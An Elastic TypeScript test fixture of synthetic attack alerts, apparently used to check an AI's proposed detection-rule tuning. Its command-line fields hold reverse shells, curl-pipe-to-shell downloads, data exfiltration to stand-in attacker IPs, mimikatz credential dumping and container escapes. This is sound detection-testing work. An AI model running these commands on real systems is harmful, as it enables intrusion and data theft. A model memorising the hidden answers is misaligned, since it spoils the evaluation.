/*
 * Copyright Elasticsearch B.V. and/or licensed to Elasticsearch B.V. under one
 * or more contributor license agreements. Licensed under the Elastic License
 * 2.0; you may not use this file except in compliance with the Elastic License
 * 2.0.
 */

/**
 * Hand-written attacks per fixture, each caught by the rule's current query, so a proposed change
 * can be replayed against them. They live in memory only: indexing them or adding them to the
 * seeded evidence would show the model the answer.
 */

export type AlertDoc = Record<string, unknown>;

type Os = 'linux' | 'windows' | 'macos';

/** Share no host, user or source ip with any seeded false positive. */
const VICTIMS = [
  { 'host.name': 'fin-ws-104', 'user.name': 'm.reyes', 'source.ip': '192.0.2.201' },
  { 'host.name': 'hr-ws-117', 'user.name': 't.okafor', 'source.ip': '192.0.2.202' },
  { 'host.name': 'eng-ws-132', 'user.name': 'l.novak', 'source.ip': '192.0.2.203' },
];

const BIN_DIR: Record<Os, string> = {
  linux: '/usr/bin/',
  macos: '/usr/local/bin/',
  windows: 'C:\\Users\\Public\\',
};

const hit = (
  victim: number,
  os: Os,
  processName: string,
  commandLine: string,
  parent: string,
  extra: AlertDoc = {}
): AlertDoc => ({
  ...VICTIMS[victim],
  'host.os.type': os,
  'process.name': processName,
  'process.command_line': commandLine,
  'process.parent.name': parent,
  'process.executable': `${BIN_DIR[os]}${processName}`,
  'event.category': ['process'],
  'event.type': ['start'],
  ...extra,
});

/** A connection the new terms rules have not seen from the noisy host. */
const to = (ip: string): AlertDoc => ({ 'destination.ip': ip });

const port = (value: number): AlertDoc => ({ 'destination.port': value });

const file = (name: string, extension: string): AlertDoc => ({
  'file.name': `${name}.${extension}`,
  'file.path': `/tmp/${name}.${extension}`,
  'file.extension': extension,
});

/** A burst from one host, far above the benign count of 4. */
const burst = (victim: number, action: string, count: number, processName: string): AlertDoc =>
  hit(victim, 'linux', processName, `${processName} -D`, 'systemd', {
    'event.action': action,
    'kibana.alert.threshold_result': { count },
  });

export const ATTACK_ALERTS: Record<string, AlertDoc[]> = {
  'fp-host-exception': [
    hit(0, 'linux', 'java', 'java -cp /tmp/.x/payload.jar Loader', 'bash'),
    hit(1, 'linux', 'java', 'java -jar /dev/shm/agent.jar 198.51.100.7:4444', 'nginx'),
  ],
  'fp-overbroad-query': [
    hit(0, 'linux', 'python3', 'python3 -c "import pty; pty.spawn(\'/bin/sh\')"', 'sshd'),
    hit(1, 'linux', 'xmrig', '/tmp/.x/xmrig -o 198.51.100.7:3333', 'cron'),
    hit(2, 'linux', 'nc', 'nc -e /bin/sh 198.51.100.7 4444', 'bash'),
  ],
  'fp-volume-suppression': [
    hit(0, 'linux', 'nmap', 'nmap -sS -p- 10.200.0.0/16', 'bash'),
    hit(1, 'windows', 'nmap', 'nmap -sV --script smb-vuln* 10.200.4.0/24', 'powershell.exe'),
  ],
  'fp-low-value-risk': [
    hit(0, 'linux', 'ssh', 'ssh -R 4444:localhost:22 root@198.51.100.7', 'bash'),
    hit(1, 'linux', 'curl', 'curl -s http://198.51.100.7/i.sh -o /tmp/i.sh', 'apache2'),
  ],
  'fp-unfixable-noise': [
    hit(0, 'linux', 'restic', 'restic -r sftp:x@198.51.100.7:/loot backup /home', 'bash'),
    hit(1, 'linux', 'helm', 'helm install miner /tmp/.x/chart', 'bash'),
    hit(2, 'linux', 'cron', 'cron -f /tmp/.x/crontab', 'bash'),
  ],
  'fp-suppression-incapable-rule-type': [
    hit(0, 'linux', 'inventory-agent', 'inventory-agent --upload /home', 'bash', to('192.0.2.210')),
    hit(
      1,
      'windows',
      'inventory-agent',
      'inventory-agent --exec cmd.exe',
      'winword.exe',
      to('192.0.2.211')
    ),
  ],
  'fp-host-exception-ci': [
    hit(0, 'linux', 'dotnet', 'dotnet /tmp/.x/beacon.dll', 'bash'),
    hit(1, 'linux', 'dotnet', 'dotnet /dev/shm/dump.dll --lsass', 'nginx'),
  ],
  'fp-host-exception-backup': [
    hit(0, 'linux', 'rsync', 'rsync -a /home/ x@198.51.100.7:/loot/', 'bash'),
    hit(1, 'linux', 'rsync', 'rsync -a /srv/finance/ rsync://203.0.113.9/in', 'sh'),
  ],
  'fp-host-exception-av': [
    hit(0, 'linux', 'clamscan', '/tmp/.x/clamscan -e /bin/sh', 'bash'),
    hit(1, 'windows', 'clamscan', 'clamscan --connect 198.51.100.7:443', 'powershell.exe'),
  ],
  'fp-host-exception-print': [
    hit(0, 'linux', 'cupsd', '/tmp/.x/cupsd -c /tmp/.x/evil.conf', 'bash'),
    hit(1, 'linux', 'cupsd', '/dev/shm/cupsd --daemon', 'sh'),
  ],
  'fp-host-exception-mdm': [
    hit(0, 'macos', 'jamf', 'jamf createAccount -username x -admin', 'bash'),
    hit(1, 'macos', 'jamf', 'jamf runScript -script /tmp/.x/persist.sh', 'osascript'),
  ],
  'fp-overbroad-wildcard-cmd': [
    hit(0, 'linux', 'bash', 'bash -i >& /dev/tcp/198.51.100.7/4444 0>&1', 'apache2'),
    hit(1, 'linux', 'nc', 'nc -e /bin/sh 198.51.100.7 4444', 'bash'),
    hit(2, 'linux', 'python3', 'python3 -c "import pty; pty.spawn(\'/bin/sh\')"', 'sshd'),
  ],
  'fp-overbroad-any-user': [
    hit(0, 'windows', 'mimikatz', 'mimikatz sekurlsa::logonpasswords', 'cmd.exe'),
    hit(1, 'windows', 'rclone', 'rclone copy C:\\Users remote:loot', 'powershell.exe'),
  ],
  'fp-overbroad-port-range': [
    hit(0, 'linux', 'bash', 'bash -i >& /dev/tcp/198.51.100.7/4444 0>&1', 'apache2', port(4444)),
    hit(1, 'linux', 'nc', 'nc 198.51.100.7 1337 -e /bin/sh', 'bash', port(1337)),
    hit(2, 'windows', 'beacon.exe', 'beacon.exe 203.0.113.9:9001', 'explorer.exe', port(9001)),
  ],
  'fp-overbroad-parent-any': [
    hit(0, 'windows', 'powershell.exe', 'powershell.exe -enc SQBFAFgA', 'winword.exe'),
    hit(1, 'linux', 'sh', 'sh -c "id; uname -a"', 'apache2'),
    hit(2, 'linux', 'bash', 'bash -c "curl 198.51.100.7|sh"', 'java'),
  ],
  'fp-overbroad-ext-match': [
    hit(0, 'windows', 'outlook.exe', 'outlook.exe', 'explorer.exe', file('invoice', 'exe')),
    hit(1, 'windows', 'chrome.exe', 'chrome.exe', 'explorer.exe', file('update', 'ps1')),
    hit(2, 'linux', 'wget', 'wget http://198.51.100.7/a.sh', 'bash', file('a', 'sh')),
  ],
  'fp-suppression-healthcheck': [
    hit(0, 'linux', 'curl', 'curl -s http://198.51.100.7/i.sh -o /tmp/i.sh', 'apache2'),
    hit(1, 'linux', 'curl', 'curl -T /tmp/dump.tgz http://203.0.113.9/u', 'bash'),
  ],
  'fp-suppression-vulnscan': [
    hit(0, 'linux', 'nessus', '/tmp/.x/nessus -e /bin/sh', 'bash'),
    hit(1, 'windows', 'nessus', 'nessus --target dc01 --exploit', 'powershell.exe'),
  ],
  'fp-suppression-inventory': [
    hit(0, 'linux', 'osqueryd', '/tmp/.x/osqueryd --extension /tmp/.x/evil.ext', 'bash'),
    hit(1, 'windows', 'osqueryd', 'osqueryd --flagfile C:\\Users\\Public\\f', 'cmd.exe'),
  ],
  'fp-suppression-patchagent': [
    hit(
      0,
      'windows',
      'wuauclt',
      'wuauclt /UpdateDeploymentProvider C:\\Users\\Public\\e.dll',
      'cmd.exe'
    ),
    hit(1, 'windows', 'wuauclt', 'wuauclt /RunHandlerComServer', 'winword.exe'),
  ],
  'fp-suppression-logship': [
    hit(0, 'linux', 'filebeat', 'filebeat -E output.logstash.hosts=198.51.100.7:5044', 'bash'),
    hit(1, 'linux', 'filebeat', '/dev/shm/filebeat -c /tmp/.x/f.yml', 'sh'),
  ],
  'fp-low-value-admin-tools': [
    hit(0, 'windows', 'psexec', 'psexec \\\\dc01 -s cmd.exe', 'powershell.exe'),
    hit(1, 'windows', 'winrm', 'winrm invoke Create wmicimv2/Win32_Process', 'winword.exe'),
    hit(2, 'windows', 'mstsc', 'mstsc /v:dc01 /restrictedadmin', 'cmd.exe'),
  ],
  'fp-low-value-devtools': [
    hit(0, 'linux', 'docker', 'docker run -v /:/host --privileged alpine chroot /host', 'bash'),
    hit(1, 'linux', 'kubectl', 'kubectl exec -it payments-db -- /bin/sh', 'nginx'),
  ],
  'fp-low-value-remote-support': [
    hit(0, 'windows', 'anydesk', 'anydesk --install C:\\Users\\Public --silent', 'powershell.exe'),
    hit(1, 'windows', 'teamviewer', 'teamviewer --assignment unattended', 'winword.exe'),
  ],
  'fp-low-value-archive': [
    hit(0, 'windows', '7z', '7z a -pS3cret C:\\Users\\Public\\x.7z C:\\Finance', 'cmd.exe'),
    hit(1, 'linux', 'tar', 'tar czf /dev/shm/x.tgz /home', 'apache2'),
  ],
  'fp-low-value-scripting': [
    hit(0, 'linux', 'python3', 'python3 -c "import pty; pty.spawn(\'/bin/sh\')"', 'sshd'),
    hit(1, 'linux', 'perl', 'perl -e \'use Socket; exec "/bin/sh -i"\'', 'apache2'),
  ],
  'fp-threshold-bruteforce-burst': [
    burst(0, 'ssh_login', 60, 'sshd'),
    burst(1, 'ssh_login', 250, 'sshd'),
  ],
  'fp-threshold-auditflood': [
    burst(0, 'auditd_flush', 80, 'auditd'),
    burst(1, 'auditd_flush', 300, 'auditd'),
  ],
  'fp-unfixable-telemetry': [
    hit(0, 'linux', 'otelcol', '/tmp/.x/otelcol --config http://198.51.100.7/c', 'bash'),
    hit(1, 'linux', 'prometheus', 'prometheus --web.enable-admin-api', 'sh'),
  ],
  'fp-unfixable-agentmesh': [
    hit(0, 'linux', 'consul', 'consul exec "curl 198.51.100.7|sh"', 'bash'),
    hit(1, 'linux', 'vault', 'vault server -config=/tmp/.x/rogue.hcl', 'apache2'),
  ],
  'fp-unfixable-buildfarm': [
    hit(0, 'linux', 'npm', 'npm install /tmp/.x/backdoor.tgz', 'nginx'),
    hit(1, 'linux', 'cargo', 'cargo run --manifest-path /dev/shm/miner/Cargo.toml', 'sh'),
  ],
  'fp-unfixable-imaging': [
    hit(0, 'linux', 'dnsmasq', 'dnsmasq --dhcp-boot=evil.efi --enable-tftp', 'bash'),
    hit(1, 'linux', 'in.tftpd', 'in.tftpd -l -s /tmp/.x', 'sh'),
  ],
  'fp-unfixable-mailflow': [
    hit(0, 'linux', 'postfix', '/tmp/.x/postfix -e /bin/sh', 'bash'),
    hit(1, 'linux', 'dovecot', 'dovecot -c /dev/shm/steal.conf', 'apache2'),
  ],
  'fp-manual-newterms-dns': [
    hit(0, 'linux', 'named', '/tmp/.x/named -g -c /tmp/.x/tunnel.conf', 'bash', to('192.0.2.212')),
    hit(1, 'linux', 'named', '/dev/shm/named', 'apache2', to('192.0.2.213')),
  ],
  'fp-manual-newterms-proxy': [
    hit(0, 'linux', 'squid', '/tmp/.x/squid -f /tmp/.x/relay.conf', 'bash', to('192.0.2.214')),
    hit(1, 'linux', 'squid', '/dev/shm/squid -N', 'sh', to('192.0.2.215')),
  ],
  'fp-manual-newterms-vpn': [
    hit(
      0,
      'linux',
      'openvpn',
      'openvpn --config /tmp/.x/exfil.ovpn --daemon',
      'bash',
      to('192.0.2.216')
    ),
    hit(
      1,
      'windows',
      'openvpn',
      'openvpn --config C:\\Users\\Public\\c.ovpn',
      'winword.exe',
      to('192.0.2.217')
    ),
  ],
  'fp-manual-newterms-ntp': [
    hit(
      0,
      'linux',
      'chronyd',
      '/tmp/.x/chronyd -q "server 198.51.100.7"',
      'bash',
      to('192.0.2.218')
    ),
    hit(1, 'linux', 'chronyd', '/dev/shm/chronyd -d', 'apache2', to('192.0.2.219')),
  ],
  'fp-overbroad-eql': [
    hit(0, 'linux', 'nc', 'nc -e /bin/sh 198.51.100.7 4444', 'apache2'),
    hit(1, 'linux', 'ncat', 'ncat 203.0.113.9 443 -e /bin/bash', 'bash'),
  ],
  'fp-overbroad-esql': [
    hit(0, 'linux', 'at', 'at -f /tmp/.x/persist.sh now + 5 minutes', 'bash'),
    hit(1, 'linux', 'at', 'at -f /dev/shm/c2.sh midnight', 'apache2'),
  ],
};
